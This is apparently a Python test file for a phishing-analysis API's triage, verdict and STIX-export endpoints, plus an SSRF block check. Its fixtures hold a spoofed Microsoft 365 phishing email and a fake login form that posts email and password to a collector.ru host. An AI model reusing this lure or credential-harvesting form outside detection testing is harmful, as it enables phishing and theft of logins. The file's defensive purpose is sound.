from __future__ import annotations

import base64

from tests.test_web_and_vision import _make_synthetic_login_png


def test_health_and_capabilities(client):
    h = client.get("/health")
    assert h.status_code == 200
    assert h.json()["status"] == "ok"

    cap = client.get("/api/v1/capabilities")
    assert cap.status_code == 200
    assert cap.json()["privacy_local_slm_only"] is True


def test_end_to_end_multimodal_triage_verdict_and_stix_export(client):
    raw_eml = (
        'From: "Microsoft 365 Security" <alert@portal-verification365.net>\r\n'
        "Reply-To: harvest@collector-node.ru\r\n"
        "Authentication-Results: mx.corp.local; spf=fail; dkim=fail; dmarc=fail\r\n"
        "Subject: URGENT: Account suspended in 24 hours\r\n"
        "Content-Type: text/html; charset=utf-8\r\n\r\n"
        "<p>Account suspended in 24 hours unless you verify your password now.</p>"
        '<a href="https://login-auth365.xyz/login.html">https://office.com/login</a>'
    )
    html = (
        "<html><head><title>Microsoft 365 Sign in</title></head><body>"
        '<form action="http://collector.ru/post.php" method="POST">'
        '<input type="email" name="email"/><input type="password" name="password"/>'
        "<button>Sign In</button></form></body></html>"
    )
    shot_b64 = base64.b64encode(_make_synthetic_login_png()).decode("ascii")

    resp = client.post(
        "/api/v1/analyze",
        json={
            "raw_eml": raw_eml,
            "target_url": "https://login-auth365.xyz/login.html",
            "html_content": html,
            "screenshot_base64": shot_b64,
            "enable_live_dns": False,
            "enable_web_sandbox": False,
            "enable_slm": False,
        },
    )
    assert resp.status_code == 200
    data = resp.json()
    inv_id = data["investigation_id"]
    assert data["journey_type"] == "COMPREHENSIVE_MULTIMODAL"
    assert data["threat_fusion"]["threat_score"] >= 85
    assert data["threat_fusion"]["severity"] == "CRITICAL"
    assert data["within_latency_sla"] is True
    assert len(data["attack_story"]["stages"]) == 7

    # Queue listing & stats
    queue = client.get("/api/v1/investigations")
    assert queue.status_code == 200
    assert any(item["investigation_id"] == inv_id for item in queue.json())

    stats = client.get("/api/v1/investigations/stats")
    assert stats.status_code == 200
    assert stats.json()["total_investigations"] >= 1

    # Record analyst verdict
    verdict_resp = client.patch(
        f"/api/v1/investigations/{inv_id}/verdict",
        json={"verdict": "CONFIRMED_PHISHING", "analyst_notes": "Verified credential-harvesting campaign."},
    )
    assert verdict_resp.status_code == 200
    assert verdict_resp.json()["verdict"] == "CONFIRMED_PHISHING"

    # Fetch detail confirms updated verdict
    detail = client.get(f"/api/v1/investigations/{inv_id}")
    assert detail.status_code == 200
    assert detail.json()["verdict"] == "CONFIRMED_PHISHING"

    # Export STIX 2.1 bundle
    stix = client.get(f"/api/v1/investigations/{inv_id}/export?format=stix")
    assert stix.status_code == 200
    bundle = stix.json()
    assert bundle["type"] == "bundle"
    assert any(obj["type"] == "indicator" for obj in bundle["objects"])
    assert any(obj["type"] == "report" for obj in bundle["objects"])

    # Fetch annotated screenshot overlay
    shot = client.get(f"/api/v1/investigations/{inv_id}/screenshot?annotated=true")
    assert shot.status_code == 200
    assert shot.headers["content-type"] == "image/png"


def test_multipart_upload_and_ssrf_rejection(client):
    resp = client.post(
        "/api/v1/analyze/multipart",
        files={"eml_file": ("suspect.eml", b"From: a@b.com\r\nSubject: Hi\r\n\r\nTest", "message/rfc822")},
        data={"enable_live_dns": "false", "enable_web_sandbox": "false", "enable_slm": "false"},
    )
    assert resp.status_code == 200
    assert resp.json()["journey_type"] == "EMAIL_INVESTIGATION"

    ssrf_resp = client.post(
        "/api/v1/analyze",
        json={"target_url": "http://127.0.0.1:9000/secret", "enable_slm": False},
    )
    assert ssrf_resp.status_code == 200
    assert ssrf_resp.json()["web_sandbox"]["capture_status"] == "BLOCKED_POLICY"
